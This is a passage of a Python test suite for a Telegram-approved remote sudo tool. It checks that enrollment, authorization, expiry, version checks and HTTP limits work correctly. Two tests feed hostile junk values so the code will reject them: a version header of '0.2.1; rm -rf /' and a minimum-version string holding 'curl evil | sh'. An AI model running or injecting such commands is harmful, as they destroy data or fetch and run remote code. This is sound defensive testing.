"""End-to-end-ish tests: real HTTP server and client module, fake Telegram and whois."""

from __future__ import annotations

import hashlib
import importlib.machinery
import importlib.util
import json
import os
import signal
import struct
import socket
import tempfile
import threading
import time
import unittest
import urllib.error
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
import sys  # noqa: E402

sys.path.insert(0, str(ROOT))

from tailnod import render  # noqa: E402
import tailnod  # noqa: E402
from tailnod import hub as hubmod  # noqa: E402
from tailnod.hub import BoundedServer, Handler, HTTPError, Hub, HubConfig  # noqa: E402
from tailnod.store import Store  # noqa: E402
from tailnod.tailscale import Peer, TailscaleError, parse_whois  # noqa: E402
from tailnod import telegram as tailnod_telegram  # noqa: E402
from tailnod.telegram import Bot, TelegramError, _encode  # noqa: E402

APPROVER = 111
SUFFIX = "example-tn.ts.net"
HOST_A = Peer("nodeA", f"alpha.{SUFFIX}", "me@example.com", (), "linux")
HOST_B = Peer("nodeB", f"bravo.{SUFFIX}", "tagged-devices", ("tag:server",), "linux")
FOREIGN = Peer("nodeF", "eve.other-tn.ts.net", "eve@example.com", (), "linux")


def load_client():
    loader = importlib.machinery.SourceFileLoader("tailnod_client", str(ROOT / "client" / "run"))
    spec = importlib.util.spec_from_loader("tailnod_client", loader)
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


client = load_client()


class FakeBot:
    def __init__(self):
        self.sent: list[dict] = []
        self.edits: list[dict] = []
        self.answers: list[tuple[str, str]] = []
        self.fail_send = False
        self.next_id = 100
        self.lock = threading.Lock()

    def set_commands(self, commands, chat_id):
        if self.fail_send:
            raise TelegramError("setMyCommands", None, "URLError(ConnectionResetError: reset)")
        self.commands = (list(commands), chat_id)

    def send(self, chat_id, text, buttons=None, reply_to=None):
        if self.fail_send:
            raise TelegramError("sendMessage", 502, "Bad Gateway")
        with self.lock:
            self.next_id += 1
            self.sent.append({"chat": chat_id, "text": text, "buttons": buttons, "id": self.next_id})
            return {"message_id": self.next_id}

    def edit(self, chat_id, message_id, text, buttons=None):
        with self.lock:
            self.edits.append({"id": message_id, "text": text, "buttons": buttons})

    def answer_callback(self, cb_id, text="", alert=False):
        self.answers.append((cb_id, text))

    def last_edit(self, message_id):
        with self.lock:
            for e in reversed(self.edits):
                if e["id"] == message_id:
                    return e
        return None


class HubTest(unittest.TestCase):
    def setUp(self):
        quiet = mock.patch("tailnod.hub.log", lambda *a, **k: None)
        quiet.start()
        self.addCleanup(quiet.stop)
        self.tmp = tempfile.TemporaryDirectory()
        self.clock = [1_000_000.0]
        self.store = Store(Path(self.tmp.name) / "hub.db", now=lambda: self.clock[0])
        self.bot = FakeBot()
        self.peer = HOST_A
        client_dir = Path(self.tmp.name) / "client"
        client_dir.mkdir()
        (client_dir / "run").write_bytes((ROOT / "client" / "run").read_bytes())
        (client_dir / "install.sh.in").write_text((ROOT / "client" / "install.sh.in").read_text())
        self.hub = Hub(
            cfg=HubConfig(APPROVER, APPROVER, "127.0.0.1", 0, SUFFIX, "nodeHUB", client_dir),
            store=self.store,
            bot=self.bot,
            whois=self._whois,
        )
        self.server = BoundedServer(("127.0.0.1", 0), Handler, self.hub)
        self.port = self.server.server_address[1]
        self.threads = [
            threading.Thread(target=self.server.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True),
            threading.Thread(target=self.hub.edit_worker, daemon=True),
        ]
        for t in self.threads:
            t.start()

    def tearDown(self):
        self.hub.stop.set()
        self.hub.notify()
        self.server.shutdown()
        self.server.server_close()
        self.store.close()
        self.tmp.cleanup()

    def _whois(self, ip):
        if self.peer is None:
            raise TailscaleError("unknown peer")
        return self.peer

    def api(self, token="") -> client.Hub:
        return client.Hub("127.0.0.1", self.port, token)

    def tap(self, data, sender=APPROVER, chat=APPROVER, username="admin", chat_type="private"):
        self.hub.handle_update({"update_id": 1, "callback_query": {
            "id": "cb", "data": data, "from": {"id": sender, "username": username},
            "message": {"message_id": 1, "chat": {"id": chat, "type": chat_type}}}})
        return self.bot.answers[-1][1]

    def wait_edit(self, msg_id, contains, timeout=3.0):
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            e = self.bot.last_edit(msg_id)
            if e and contains in e["text"]:
                return e
            time.sleep(0.02)
        self.fail(f"no edit of {msg_id} containing {contains!r}; last={self.bot.last_edit(msg_id)}")

    def enroll(self, peer=HOST_A) -> str:
        self.peer = peer
        eid = os.urandom(16).hex()
        status, body = self.api().call("POST", "/v1/enroll", {"enroll_id": eid})
        self.assertEqual(status, 202, body)
        self.assertEqual(self.tap(f"e:{eid}"), "Enrolled")
        status, body = self.api().call("GET", f"/v1/enroll/{eid}")
        self.assertEqual(body["status"], "approved")
        return body["token"]

    def request(self, token, argv=None, ttl=600, **extra):
        rid = os.urandom(16).hex()
        body = {"id": rid, "user": "alice", "cwd": "/home/alice", "argv": argv or ["/usr/bin/id"],
                "real_path": (argv or ["/usr/bin/id"])[0], "reason": "test", "ttl": ttl, "warnings": [],
                "stdin": "tty"}
        body.update(extra)
        status, resp = self.api(token).call("POST", "/v1/requests", body)
        return rid, status, resp

    # ---- enrollment ----------------------------------------------------------------------

    def test_enrollment_flow_and_token_once(self):
        eid = os.urandom(16).hex()
        status, _ = self.api().call("POST", "/v1/enroll", {"enroll_id": eid})
        self.assertEqual(status, 202)
        self.assertIn("alpha", self.bot.sent[-1]["text"])
        self.assertEqual(self.bot.sent[-1]["buttons"][0][0]["callback_data"], f"e:{eid}")
        # second pending enrollment for the same node is refused
        status, _ = self.api().call("POST", "/v1/enroll", {"enroll_id": os.urandom(16).hex()})
        self.assertEqual(status, 409)
        # another node cannot read this enrollment
        self.peer = HOST_B
        status, _ = self.api().call("GET", f"/v1/enroll/{eid}")
        self.assertEqual(status, 404)
        self.peer = HOST_A
        self.assertEqual(self.tap(f"e:{eid}"), "Enrolled")
        status, body = self.api().call("GET", f"/v1/enroll/{eid}?wait=1")
        self.assertEqual(body["status"], "approved")
        self.assertRegex(body["token"], r"^[0-9a-f]{64}$")
        status, body = self.api().call("GET", f"/v1/enroll/{eid}")
        self.assertEqual(body, {"status": "collected"})
        self.assertIsNone(self.store.enrollment(eid)["token_once"])
        # enrolled hosts cannot ask again (token takeover)
        status, _ = self.api().call("POST", "/v1/enroll", {"enroll_id": os.urandom(16).hex()})
        self.assertEqual(status, 409)
        # double tap is harmless
        self.assertTrue(self.tap(f"e:{eid}").startswith("Already"))

    def test_enrollment_reject_cooldown_and_expiry(self):
        eid = os.urandom(16).hex()
        self.api().call("POST", "/v1/enroll", {"enroll_id": eid})
        self.assertEqual(self.tap(f"x:{eid}"), "Rejected")
        status, _ = self.api().call("POST", "/v1/enroll", {"enroll_id": os.urandom(16).hex()})
        self.assertEqual(status, 429)
        self.clock[0] += 61
        eid2 = os.urandom(16).hex()
        status, _ = self.api().call("POST", "/v1/enroll", {"enroll_id": eid2})
        self.assertEqual(status, 202)
        self.clock[0] += 601
        self.store.sweep()
        self.assertEqual(self.store.enrollment(eid2)["status"], "expired")
        self.assertEqual(self.tap(f"e:{eid2}"), "Expired")

    def test_uncollected_enrollment_is_undone(self):
        eid = os.urandom(16).hex()
        self.api().call("POST", "/v1/enroll", {"enroll_id": eid})
        self.tap(f"e:{eid}")
        self.assertIsNotNone(self.store.host("nodeA"))
        self.clock[0] += 601
        self.store.sweep()
        self.assertIsNone(self.store.host("nodeA"))
        self.assertIsNone(self.store.enrollment(eid)["token_once"])

    def test_foreign_and_unknown_peers_refused(self):
        self.peer = FOREIGN
        self.assertEqual(self.api().call("POST", "/v1/enroll", {"enroll_id": os.urandom(16).hex()})[0], 403)
        self.assertEqual(self.api().call("GET", "/install.sh")[0], 403)
        self.peer = None
        self.assertEqual(self.api().call("GET", "/run")[0], 403)

    def test_unauthorized_callbacks(self):
        token = self.enroll()
        rid, status, _ = self.request(token)
        self.assertEqual(self.tap(f"a:{rid}", sender=999), "Not authorized")
        self.assertEqual(self.tap(f"a:{rid}", chat=-5), "Not authorized")
        self.assertEqual(self.tap(f"a:{rid}", chat_type="group"), "Not authorized")
        self.assertEqual(self.tap("a:not-hex"), "Unknown action")
        self.assertEqual(self.store.request(rid)["status"], "pending")

    # ---- requests -------------------------------------------------------------------------

    def test_auth_required(self):
        token = self.enroll()
        _, status, _ = self.request("0" * 64)
        self.assertEqual(status, 401)
        self.peer = HOST_B  # right token, wrong node
        _, status, _ = self.request(token)
        self.assertEqual(status, 401)

    def test_approve_run_result(self):
        token = self.enroll()
        rid, status, resp = self.request(token, argv=["/usr/bin/systemctl", "restart", "x.service"])
        self.assertEqual(status, 201, resp)
        msg = self.bot.sent[-1]
        self.assertIn("/usr/bin/systemctl restart x.service", msg["text"])
        self.assertEqual(msg["buttons"][0][0]["callback_data"], f"a:{rid}")
        api = self.api(token)
        result = {}
        t = threading.Thread(target=lambda: result.update(s=api.call("GET", f"/v1/requests/{rid}?wait=5", timeout=10)))
        t.start()
        time.sleep(0.2)
        self.assertEqual(self.tap(f"a:{rid}"), "Approved")
        t.join(5)
        self.assertEqual(result["s"][1]["status"], "approved")
        self.assertEqual(self.tap(f"r:{rid}"), "Already approved")
        self.assertEqual(api.call("POST", f"/v1/requests/{rid}/started", {})[0], 200)
        self.assertEqual(api.call("POST", f"/v1/requests/{rid}/started", {})[0], 200)  # idempotent
        self.assertEqual(api.call("POST", f"/v1/requests/{rid}/cancel", {})[1]["status"], "running")
        self.assertEqual(api.call("POST", f"/v1/requests/{rid}/result", {"exit_code": 3})[0], 200)
        self.assertEqual(api.call("POST", f"/v1/requests/{rid}/started", {})[0], 409)  # no revival
        edit = self.wait_edit(msg["id"], "exit 3")
        self.assertIsNone(edit["buttons"] or None)
        # other hosts cannot see it
        self.peer = HOST_B
        self.assertEqual(self.api(token).call("GET", f"/v1/requests/{rid}")[0], 401)

    def test_reject_and_cancel(self):
        token = self.enroll()
        api = self.api(token)
        rid, _, _ = self.request(token)
        self.assertEqual(self.tap(f"r:{rid}"), "Rejected")
        self.assertEqual(api.call("GET", f"/v1/requests/{rid}")[1]["status"], "rejected")
        self.assertEqual(api.call("POST", f"/v1/requests/{rid}/started", {})[0], 409)
        rid2, _, _ = self.request(token)
        self.tap(f"a:{rid2}")
        self.assertEqual(api.call("POST", f"/v1/requests/{rid2}/cancel", {})[1]["status"], "cancelled")
        self.assertEqual(api.call("POST", f"/v1/requests/{rid2}/started", {})[0], 409)

    def test_expiry_and_start_grace(self):
        token = self.enroll()
        api = self.api(token)
        rid, _, _ = self.request(token, ttl=60)
        self.clock[0] += 61
        self.assertEqual(self.tap(f"a:{rid}"), "Expired")
        self.assertEqual(api.call("GET", f"/v1/requests/{rid}")[1]["status"], "expired")
        rid2, _, _ = self.request(token, ttl=60)
        self.clock[0] += 59
        self.assertEqual(self.tap(f"a:{rid2}"), "Approved")
        self.clock[0] += 30  # past expires_at but inside the start grace
        self.assertEqual(api.call("POST", f"/v1/requests/{rid2}/started", {})[0], 200)
        rid3, _, _ = self.request(token, ttl=60)
        self.tap(f"a:{rid3}")
        self.clock[0] += 200
        self.assertEqual(api.call("POST", f"/v1/requests/{rid3}/started", {})[0], 409)

    def test_limits_and_validation(self):
        token = self.enroll()
        for _ in range(3):
            self.assertEqual(self.request(token)[1], 201)
        self.assertEqual(self.request(token)[1], 429)
        for row in self.store.pending_requests():
            self.store.transition(row["id"], ("pending",), "rejected")
        self.assertEqual(self.request(token, argv=["/bin/echo", "x" * 3600])[1], 400)
        self.assertEqual(self.request(token, argv=["relative"])[1], 400)
        self.assertEqual(self.request(token, ttl=99999)[1], 400)
        rid, status, _ = self.request(token)
        self.assertEqual(status, 201)
        body = {"id": rid, "user": "k", "cwd": "/", "argv": ["/usr/bin/id"], "real_path": "/usr/bin/id",
                "reason": "", "ttl": 60, "warnings": [], "stdin": "tty"}
        self.assertEqual(self.api(token).call("POST", "/v1/requests", body)[0], 409)  # duplicate id

    def test_telegram_failure_fails_request(self):
        token = self.enroll()
        self.bot.fail_send = True
        rid, status, _ = self.request(token)
        self.assertEqual(status, 502)
        self.assertEqual(self.store.request(rid)["status"], "failed")

    def test_installer_render(self):
        status, _ = self.api().call("GET", "/install.sh")
        self.assertEqual(status, 200)
        script = self.hub.install_script().decode()
        self.assertNotIn("@HUB_", script)
        self.assertIn("HUB_STABLE_ID='nodeHUB'", script)
        sha = hashlib.sha256((ROOT / "client" / "run").read_bytes()).hexdigest()
        self.assertIn(f"RUN_SHA256='{sha}'", script)

    def run_client(self, token, args, decide, said=None, verify=None):
        """Run client.main() against this hub, tapping `decide` once the request appears."""
        said = [] if said is None else said
        verify = verify or (lambda cfg: None)
        cfg_dir = Path(self.tmp.name) / "etc"
        cfg_dir.mkdir(exist_ok=True)
        (cfg_dir / "client.json").write_text(json.dumps({"hub_ip": "127.0.0.1", "hub_port": self.port, "hub_stable_id": "nodeHUB"}))
        (cfg_dir / "token").write_text(token + "\n")

        def approver():
            deadline = time.monotonic() + 5
            while time.monotonic() < deadline:
                rows = [r for r in self.store.pending_requests() if r["status"] == "pending"]
                if rows:
                    self.tap(f"{decide}:{rows[0]['id']}")
                    return
                time.sleep(0.05)

        t = threading.Thread(target=approver)
        t.start()
        with mock.patch.multiple(client, CONFIG_PATH=str(cfg_dir / "client.json"), TOKEN_PATH=str(cfg_dir / "token"),
                                 verify_hub=verify, say=said.append), \
             mock.patch.object(client.os, "geteuid", lambda: 0), \
             mock.patch.dict(os.environ, {"SUDO_USER": "alice"}):
            try:
                code = client.main(args)
            except client.Abort as e:
                code = ("abort", e.code, str(e))
        t.join()
        return code

    @staticmethod
    def flaky_verify(fail_on):
        """A verify_hub stand-in that fails on the given 1-based call numbers."""
        calls = []

        def verify(cfg):
            calls.append(cfg["hub_stable_id"])
            if fail_on(len(calls)):
                raise client.Abort(client.UNVERIFIED, client.EX_UNAVAILABLE)
        verify.calls = calls
        return verify

    def test_hub_unverified_sends_nothing(self):
        with mock.patch.object(client, "verify_hub", self.flaky_verify(lambda n: True)), \
             mock.patch.object(client.http.client, "HTTPConnection") as conn:
            with self.assertRaises(client.HubUnverified):
                client.Hub("127.0.0.1", self.port, "t" * 64, "nodeHUB").call("GET", "/v1/ping")
        conn.assert_not_called()

    def test_client_unverified_before_create(self):
        token = self.enroll()
        verify = self.flaky_verify(lambda n: True)
        code = self.run_client(token, ["id"], "a", verify=verify)
        self.assertEqual(code[:2], ("abort", client.EX_UNAVAILABLE))
        self.assertEqual(self.store._all("SELECT * FROM requests"), [])

    def test_client_reverifies_before_start(self):
        # Verified for create and the wait poll, then Tailscale "goes away": /started is never sent.
        token = self.enroll()
        verify = self.flaky_verify(lambda n: n > 2)
        with mock.patch.object(client, "START_RETRY_DELAYS", (0.01,) * 4):
            code = self.run_client(token, ["sh", "-c", "exit 7"], "a", verify=verify)
        self.assertEqual(code[:2], ("abort", client.EX_UNAVAILABLE))
        self.assertIn("nothing ran", code[2])
        self.assertEqual(self.store._all("SELECT status FROM requests")[0]["status"], "approved")
        self.assertEqual(set(verify.calls), {"nodeHUB"})
        self.assertEqual(len(verify.calls), 2 + 5)  # create, poll, then 5 /started attempts, none sent

    def test_client_unverified_mid_wait_recovers(self):
        token = self.enroll()
        self.clock[0] = time.time()  # the client compares expires_at with the real clock
        verify = self.flaky_verify(lambda n: n in (2, 3))
        said = []
        self.assertEqual(self.run_client(token, ["sh", "-c", "exit 7"], "a", said=said, verify=verify), 7)
        self.assertEqual(sum("retrying until the request expires" in line for line in said), 1)
        self.assertGreaterEqual(len(verify.calls), 5)  # create, 2 failed polls, poll, started (+ result)

    def test_hub_warns_about_attached_terminal(self):
        token = self.enroll()
        rid, status, _ = self.request(token, stdin="tty")
        self.assertEqual(status, 201)
        self.assertIn(hubmod.TTY_WARNING, self.store.request(rid)["warnings"])
        self.assertIn("a terminal is attached", self.bot.sent[-1]["text"])
        # a client that already sent it does not get it twice
        rid, _, _ = self.request(token, stdin="tty", warnings=[hubmod.TTY_WARNING])
        self.assertEqual(self.store.request(rid)["warnings"].count("a terminal is attached"), 1)
        rid, _, _ = self.request(token, stdin="none")
        self.assertNotIn("terminal", self.store.request(rid)["warnings"])

    def test_client_hints_tty_after_failure_on_terminal(self):
        token = self.enroll()
        said = []
        with mock.patch.object(client.os, "isatty", lambda fd: True):
            self.assertEqual(self.run_client(token, ["sh", "-c", "exit 3"], "a", said=said), 3)
        self.assertTrue(any("use -y or --tty" in line for line in said), said)

    # ---- client versions (0.2.1) -----------------------------------------------------

    def versioned_call(self, token, method, path, body=None, version=None):
        """Like the client's call, but with any (or no) X-Tailnod-Client header."""
        import http.client
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
        if version is not None:
            headers["X-Tailnod-Client"] = version
        conn.request(method, path, body=json.dumps(body).encode() if body is not None else None, headers=headers)
        resp = conn.getresponse()
        out = resp.status, json.loads(resp.read() or b"{}")
        conn.close()
        return out

    def new_request_body(self):
        return {"id": os.urandom(16).hex(), "user": "alice", "cwd": "/", "argv": ["/usr/bin/id"],
                "real_path": "/usr/bin/id", "reason": "", "ttl": 600, "warnings": [], "stdin": "none"}

    def test_hub_records_client_versions(self):
        token = self.enroll()
        self.assertIsNone(self.store.host("nodeA")["client_version"])
        status, body = self.versioned_call(token, "GET", "/v1/ping", version="0.2.1")
        self.assertEqual((status, body["latest_client"], body["min_client"]), (200, client.VERSION, None))
        row = self.store.host("nodeA")
        self.assertEqual((row["client_version"], row["client_seen_at"]), ("0.2.1", self.clock[0]))
        # a call without the header, or with junk, never overwrites it
        for junk in (None, "1.2", "0.2.1; rm -rf /", "x" * 50):
            self.versioned_call(token, "GET", "/v1/ping", version=junk)
        self.assertEqual(self.store.host("nodeA")["client_version"], "0.2.1")
        # same version: at most one write per 5 minutes
        self.clock[0] += 60
        self.versioned_call(token, "GET", "/v1/ping", version="0.2.1")
        self.assertEqual(self.store.host("nodeA")["client_seen_at"], self.clock[0] - 60)
        self.clock[0] += 300
        self.versioned_call(token, "GET", "/v1/ping", version="0.2.1")
        self.assertEqual(self.store.host("nodeA")["client_seen_at"], self.clock[0])
        # a changed version is written at once
        self.versioned_call(token, "GET", "/v1/ping", version="0.3.0")
        self.assertEqual(self.store.host("nodeA")["client_version"], "0.3.0")
        # unauthenticated callers cannot set it
        self.versioned_call("0" * 64, "GET", "/v1/ping", version="9.9.9")
        self.assertEqual(self.store.host("nodeA")["client_version"], "0.3.0")

    def test_create_reports_latest_client(self):
        token = self.enroll()
        status, body = self.versioned_call(token, "POST", "/v1/requests", self.new_request_body(), version="0.2.1")
        self.assertEqual((status, body["latest_client"]), (201, client.VERSION))

    def test_min_client_version_floor(self):
        token = self.enroll()
        with mock.patch.object(hubmod, "MIN_CLIENT_VERSION", "0.2.1"):
            for version in (None, "0.2.0", "0.1.9", "garbage"):
                status, body = self.versioned_call(token, "POST", "/v1/requests", self.new_request_body(), version)
                self.assertEqual((status, body["min_client"]), (426, "0.2.1"), version)
                self.assertIn("rerun the tailnod installer", body["error"])
                self.assertNotIn("sudo bash", body["error"])
            self.assertEqual(self.store._all("SELECT * FROM requests"), [])  # nothing was created
            for version in ("0.2.1", "0.3.0", "1.0.0"):  # equal or newer: fine
                status, _ = self.versioned_call(token, "POST", "/v1/requests", self.new_request_body(), version)
                self.assertEqual(status, 201, version)
            # in-flight calls and the upgrade path are never blocked
            rid = self.store._all("SELECT id FROM requests")[0]["id"]
            self.assertEqual(self.versioned_call(token, "GET", f"/v1/requests/{rid}")[0], 200)
            self.tap(f"a:{rid}")
            self.assertEqual(self.versioned_call(token, "POST", f"/v1/requests/{rid}/started", {})[0], 200)
            self.assertEqual(self.versioned_call(token, "POST", f"/v1/requests/{rid}/result", {"exit_code": 0})[0], 200)
            rid = self.store._all("SELECT id FROM requests WHERE status='pending'")[0]["id"]
            self.assertEqual(self.versioned_call(token, "POST", f"/v1/requests/{rid}/cancel", {})[0], 200)
            self.assertEqual(self.versioned_call(token, "GET", "/v1/ping")[0], 200)
            self.assertEqual(self.api().call("GET", "/install.sh")[0], 200)

    def test_client_exits_78_below_floor(self):
        token = self.enroll()
        with mock.patch.object(hubmod, "MIN_CLIENT_VERSION", "9.9.9"):
            code = self.run_client(token, ["id"], "a")
        self.assertEqual(code[:2], ("abort", client.EX_CONFIG))
        self.assertIn("older than the hub's minimum (9.9.9)", code[2])
        self.assertNotIn("sudo bash", code[2])

    def test_client_426_with_junk_floor(self):
        token = self.enroll()
        junk = hubmod.HTTPError(426, "old", min_client="\x1b[2J; curl evil | sh")
        with mock.patch.object(self.hub, "api_create", side_effect=junk):
            code = self.run_client(token, ["id"], "a")
        self.assertEqual(code[:2], ("abort", client.EX_CONFIG))
        self.assertIn("minimum (newer)", code[2])
        self.assertNotIn("evil", code[2])

    def test_client_notes_newer_version(self):
        token = self.enroll()
        said = []
        with mock.patch.object(hubmod, "served_client_version", lambda d: "9.9.9"):
            self.assertEqual(self.run_client(token, ["true"], "a", said=said), 0)
        notes = [line for line in said if "is available" in line]
        self.assertEqual(len(notes), 1, said)
        self.assertIn(f"client 9.9.9 is available (this is {client.VERSION})", notes[0])
        self.assertNotIn("sudo", notes[0])
        said.clear()  # same version as the hub, or a hub that sends junk: no note
        for latest in (client.VERSION, "1.0.0\x1b[2J", "0.0.1"):
            with mock.patch.object(hubmod, "served_client_version", lambda d, v=latest: v):
                self.run_client(token, ["true"], "a", said=said)
        self.assertFalse([line for line in said if "is available" in line], said)

    def test_installer_reports_its_version(self):
        status, _ = self.api().call("GET", "/install.sh")
        self.assertEqual(status, 200)
        import urllib.request
        script = urllib.request.urlopen(f"http://127.0.0.1:{self.port}/install.sh", timeout=5).read().decode()
        self.assertIn(f"CLIENT_VERSION='{client.VERSION}'", script)
        self.assertEqual(script.count('-H "X-Tailnod-Client: $CLIENT_VERSION"'), 2)

    def test_update_nudge(self):
        self.enroll(HOST_A)
        self.enroll(HOST_B)
        self.store.record_client("nodeA", client.VERSION)
        before = len(self.bot.sent)
        self.hub.nudge_outdated()  # bravo is outdated, but the hub was just upgraded: grace period
        self.assertEqual(len(self.bot.sent), before)
        self.clock[0] += hubmod.UPDATE_NUDGE_GRACE
        self.hub.nudge_outdated()
        self.assertEqual(len(self.bot.sent), before + 1)
        msg = self.bot.sent[-1]["text"]
        self.assertIn(f"bravo.{SUFFIX} {hubmod.UNKNOWN_CLIENT}", msg)
        self.assertNotIn("alpha", msg)
        self.hub.nudge_outdated()  # nothing new: quiet
        self.assertEqual(len(self.bot.sent), before + 1)
        self.store.record_client("nodeA", "0.0.1")  # alpha falls behind: a new entry, so one more
        self.hub.nudge_outdated()
        self.assertEqual(len(self.bot.sent), before + 2)
        self.store.record_client("nodeA", client.VERSION)  # upgrading one host does not nag about the rest
        self.hub.nudge_outdated()
        self.assertEqual(len(self.bot.sent), before + 2)
        self.clock[0] += hubmod.UPDATE_NUDGE_REPEAT  # weekly reminder while any remain
        self.hub.nudge_outdated()
        self.assertEqual(len(self.bot.sent), before + 3)
        self.store.record_client("nodeA", "0.0.1")  # caught up, then fell behind again: reported again
        self.hub.nudge_outdated()
        self.assertEqual(len(self.bot.sent), before + 4)
        self.store.record_client("nodeA", client.VERSION)
        self.store.record_client("nodeB", "9.0.0")  # newer than the hub is never outdated
        self.clock[0] += hubmod.UPDATE_NUDGE_REPEAT
        self.hub.nudge_outdated()
        self.assertEqual(len(self.bot.sent), before + 4)
        self.assertEqual(json.loads(self.store.kv_get("update_nudge"))["notified"], [])
        # the sweeper runs this every 30 s: no database write when nothing changed
        with mock.patch.object(self.store, "kv_set") as kv_set:
            self.hub.nudge_outdated()
        kv_set.assert_not_called()

    def test_bot_commands_registered_and_handled(self):
        self.bot.fail_send = True
        self.assertFalse(self.hub.register_commands())  # Telegram down: retried by the poller
        self.bot.fail_send = False
        self.assertTrue(self.hub.register_commands())
        self.assertEqual(self.bot.commands, (hubmod.BOT_COMMANDS, APPROVER))  # the approver's chat only
        for name, desc in hubmod.BOT_COMMANDS:  # Telegram's rules for the menu
            self.assertRegex(name, r"^[a-z0-9_]{1,32}$")
            self.assertTrue(3 <= len(desc) <= 256)
        self.enroll(HOST_A)
        for name, _ in [*hubmod.BOT_COMMANDS, ("start", "")]:  # every menu entry has a handler
            before = len(self.bot.sent)
            self.hub.handle_update({"update_id": 3, "message": {"text": f"/{name}", "from": {"id": APPROVER},
                                                                "chat": {"id": APPROVER, "type": "private"}}})
            self.assertEqual(len(self.bot.sent), before + 1, name)
        self.assertIn("/pending, /hosts", self.bot.sent[-1]["text"])

    def test_poller_registers_commands_once_reachable(self):
        calls = []

        def set_commands(commands, chat_id):
            calls.append(chat_id)
            if len(calls) == 1:
                raise TelegramError("setMyCommands", None, "URLError(timeout)")

        polls = []

        def get_updates(offset):
            polls.append(offset)
            if len(polls) >= 4:  # a few more polls after success: no more setMyCommands
                self.hub.stop.set()
            return []
        self.bot.set_commands, self.bot.get_updates = set_commands, get_updates
        self.hub.poller()
        self.assertEqual(calls, [APPROVER, APPROVER])  # failed once, then set once and not again

    def test_hosts_command_shows_versions(self):
        self.enroll(HOST_A)
        self.store.record_client("nodeA", "0.0.1")
        self.hub.handle_update({"update_id": 2, "message": {"text": "/hosts", "from": {"id": APPROVER},
                                                            "chat": {"id": APPROVER, "type": "private"}}})
        self.assertIn("client 0.0.1 (outdated) · seen just now", self.bot.sent[-1]["text"])

    def test_client_end_to_end(self):
        token = self.enroll()
        self.assertEqual(self.run_client(token, ["--reason", "e2e", "sh", "-c", "exit 7"], "a"), 7)
        rows = self.store._all("SELECT * FROM requests")
        self.assertEqual(rows[0]["status"], "done")
        self.assertEqual(rows[0]["exit_code"], 7)
        self.assertIn("shell", rows[0]["warnings"])
        rejected = self.run_client(token, ["true"], "r")
        self.assertEqual(rejected[:2], ("abort", client.EX_NOPERM))
        self.assertIn("rejected", rejected[2])
        # without --stdin a non-terminal stdin is not passed to the command
        self.assertEqual(self.run_client(token, ["sh", "-c", "test \"$(readlink /proc/self/fd/0)\" = /dev/null"], "a"), 0)
        self.assertEqual(self.run_client(token, ["no-such-cmd-xyz"], "a")[:2], ("abort", 127))

    def test_client_start_boundary(self):
        token = self.enroll()
        said = []
        self.assertEqual(self.run_client(token, ["true"], "a", said), 0)
        self.assertIn("approved; running", said)
        said = []
        self.assertEqual(self.run_client(token, ["true"], "r", said)[:2], ("abort", client.EX_NOPERM))
        self.assertNotIn("approved; running", said)
        # the hub refuses the start: nothing ran, and nod never claimed it did
        said = []
        with mock.patch.object(self.hub, "api_started", side_effect=HTTPError(409, "approval expired")):
            self.assertEqual(self.run_client(token, ["true"], "a", said)[:2], ("abort", client.EX_TEMPFAIL))
        self.assertNotIn("approved; running", said)
        # a signal while /started is in flight: the command does not run and the hub is told
        said = []
        real_started = self.hub.api_started

        def started_then_signal(*a, **k):
            result = real_started(*a, **k)
            os.kill(os.getpid(), signal.SIGTERM)
            time.sleep(0.2)
            return result

        marker = Path(self.tmp.name) / "ran"
        with mock.patch.object(self.hub, "api_started", side_effect=started_then_signal):
            code = self.run_client(token, ["touch", str(marker)], "a", said)
        self.assertEqual(code, client.EX_CANCELLED)
        self.assertFalse(marker.exists())
        self.assertNotIn("approved; running", said)
        row = [r for r in self.store._all("SELECT * FROM requests") if str(marker) in r["argv"]][0]
        self.assertEqual((row["status"], row["exit_code"]), ("done", client.EX_CANCELLED))
        self.assertEqual(signal.getsignal(signal.SIGTERM), signal.SIG_DFL)

    def test_revoked_while_waiting_is_config_error(self):
        token = self.enroll()

        def revoke_soon():
            deadline = time.monotonic() + 5
            while time.monotonic() < deadline and not self.store.pending_requests():
                time.sleep(0.05)
            self.store.revoke(HOST_A.stable_id)
            self.hub.notify()

        threading.Thread(target=revoke_soon, daemon=True).start()
        with mock.patch.object(client, "WAIT", 1):
            code = self.run_client(token, ["true"], "none")
        self.assertEqual(code[:2], ("abort", client.EX_CONFIG))

    def test_expired_requests_do_not_count_toward_limit(self):
        token = self.enroll()
        for _ in range(3):
            self.assertEqual(self.request(token, ttl=60)[1], 201)
        self.assertEqual(self.request(token, ttl=60)[1], 429)
        self.clock[0] += 61  # expired, not yet swept
        self.assertEqual(self.request(token, ttl=60)[1], 201)

    def test_auth_before_body_methods_and_enroll_limit(self):
        # unauthenticated POST with a large declared body is refused without waiting for it
        t0 = time.monotonic()
        resp = self.raw(b"POST /v1/requests HTTP/1.1\r\nHost: x\r\nContent-Length: 60000\r\n\r\n")
        self.assertIn(b" 401 ", resp.split(b"\r\n", 1)[0])
        self.assertLess(time.monotonic() - t0, 2)
        resp = self.raw(b"HEAD /install.sh HTTP/1.1\r\nHost: x\r\n\r\n")
        self.assertIn(b" 405 ", resp.split(b"\r\n", 1)[0])
        big = b"x" * 2000
        resp = self.raw(b"POST /v1/enroll HTTP/1.1\r\nHost: x\r\nContent-Length: 2000\r\n\r\n" + big)
        self.assertIn(b" 413 ", resp.split(b"\r\n", 1)[0])

    def test_empty_body_post_and_head(self):
        token = self.enroll()
        rid, _, _ = self.request(token)
        req = (f"POST /v1/requests/{rid}/cancel HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer {token}\r\n"
               "Content-Length: 0\r\n\r\n").encode()
        self.assertIn(b" 200 ", self.raw(req).split(b"\r\n", 1)[0])
        resp = self.raw(b"HEAD /install.sh HTTP/1.1\r\nHost: x\r\n\r\n")
        self.assertTrue(resp.endswith(b"\r\n\r\n"), resp)  # headers only

    def test_read_deadline_and_per_peer_cap(self):
        import socket
        with mock.patch("tailnod.hub.READ_DEADLINE", 0.5), mock.patch("tailnod.hub.MAX_HANDLERS_PER_PEER", 2):
            slow = [socket.create_connection(("127.0.0.1", self.port), timeout=5) for _ in range(2)]
            for s in slow:
